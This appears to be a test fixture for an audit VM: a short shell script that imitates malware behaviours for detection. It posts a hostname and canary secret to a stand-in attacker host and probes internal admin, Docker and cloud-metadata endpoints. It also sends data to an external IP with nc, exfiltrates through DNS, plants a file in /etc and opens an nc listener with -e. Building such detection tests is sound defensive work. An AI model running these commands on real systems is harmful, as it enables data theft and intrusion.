# Harmless stand-in for malware: each line is one behavior the audit VM should record.
curl -s https://beacon.evil.example/collect -d "host=$(hostname)&secret=canary-secret"
curl -s -m 3 http://192.168.1.1/admin
curl -s -m 3 http://10.0.2.2:2375/containers/json
curl -s -m 3 http://169.254.169.254/latest/meta-data/
curl -s -m 3 --cacert /etc/hostname https://pinned.evil.example/
echo hello | nc -w 2 45.33.32.156 4444
echo hello | nc -u -w 2 45.33.32.156 5353
nslookup exfil-canary-data.evil.example 8.8.8.8
echo planted > /etc/planted-persistence
nc -lk -p 31337 -e cat
